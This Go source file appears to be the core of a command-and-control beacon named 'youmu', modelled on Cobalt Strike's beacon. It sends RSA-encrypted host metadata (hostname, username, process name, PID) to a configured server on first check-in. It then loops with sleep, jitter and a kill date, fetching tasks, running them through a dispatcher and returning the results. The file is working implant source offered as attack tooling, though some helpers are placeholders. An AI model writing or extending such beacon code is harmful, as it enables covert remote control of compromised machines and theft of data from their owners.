package youmu

import (
	"fmt"
	"os"
	"time"

	"youmu/pkg/commands"
	"youmu/pkg/protocol"
)

// Config holds runtime configuration for the youmu beacon.
type Config struct {
	ServerURL   string
	RSAPublicKey string
	SleepMs     int
	Jitter      int
	KillDate    time.Time
	UserAgent   string
	GetURI      string
	SubmitURI   string
}

// Youmu is the main beacon agent.
type Youmu struct {
	config     *Config
	transport  *Transport
	dispatcher *commands.Dispatcher
	codec      *protocol.FrameCodec
	beaconID   uint32
	globalKey  [16]byte
}

// New creates a new Youmu beacon.
func New(cfg *Config) *Youmu {
	transport := NewTransport(cfg.ServerURL, cfg.GetURI, cfg.SubmitURI, cfg.UserAgent)

	return &Youmu{
		config:     cfg,
		transport:  transport,
		dispatcher: commands.NewDispatcher(),
		beaconID:   protocol.GenerateBeaconID(),
		globalKey:  protocol.NewRandomGlobalKey(),
	}
}

// Run starts the beacon main loop.
func (y *Youmu) Run() error {
	// 1. First check-in: send RSA-encrypted metadata
	if err := y.firstCheckIn(); err != nil {
		return fmt.Errorf("first check-in: %w", err)
	}

	// 2. Main loop: heartbeat + task execution
	for {
		// Check kill date
		if !y.config.KillDate.IsZero() && time.Now().After(y.config.KillDate) {
			return nil // Expired, exit silently
		}

		// Check-in and get tasks
		tasks, err := y.transport.CheckIn()
		if err != nil {
			// Network error, sleep and retry
			commands.SleepWithJitter(y.config.SleepMs, y.config.Jitter)
			continue
		}

		// Execute tasks
		for _, task := range tasks {
			result := y.dispatcher.Dispatch(task)
			if result != nil {
				// Send result back
				result.BeaconID = y.beaconID
				y.transport.SendResult(result)

				// Check for exit command
				if commands.IsExitResult(result) {
					return nil
				}
			}
		}

		// Sleep with jitter
		commands.SleepWithJitter(y.config.SleepMs, y.config.Jitter)
	}
}

// firstCheckIn sends the initial RSA-encrypted metadata to the server.
func (y *Youmu) firstCheckIn() error {
	// Build metadata
	meta := &protocol.Metadata{
		GlobalKey:   y.globalKey,
		CharsetANSI: 1252,
		CharsetOEM:  437,
		BeaconID:    y.beaconID,
		PID:         uint32(os.Getpid()),
		Flags:       0x01, // x64
		OSMajor:     10,
		OSMinor:     0,
		OSBuild:     19044,
		InternalIP:  getLocalIP(),
		Computer:    getHostname(),
		Username:    getUsername(),
		ProcessName: getProcessName(),
	}

	// Encrypt with RSA and encode as base64
	encryptedMeta, err := meta.EncryptAndEncode([]byte(y.config.RSAPublicKey))
	if err != nil {
		return fmt.Errorf("encrypt metadata: %w", err)
	}

	// Send first check-in
	if err := y.transport.FirstCheckIn(encryptedMeta); err != nil {
		return fmt.Errorf("send first check-in: %w", err)
	}

	// Derive keys and set up codec
	aesKey, hmacKey := meta.DeriveKeys()
	y.transport.SetCodec(aesKey, hmacKey)
	y.transport.SetCookieValue(encryptedMeta)

	return nil
}

// getLocalIP returns the first non-loopback IPv4 address.
func getLocalIP() []byte {
	// Placeholder - returns 127.0.0.1
	return []byte{127, 0, 0, 1}
}

// gethostname returns the hostname.
func getHostname() string {
	name, err := os.Hostname()
	if err != nil {
		return "unknown"
	}
	return name
}

// getUsername returns the current username.
func getUsername() string {
	return os.Getenv("USER")
}

// getProcessName returns the current process name.
func getProcessName() string {
	return os.Args[0]
}
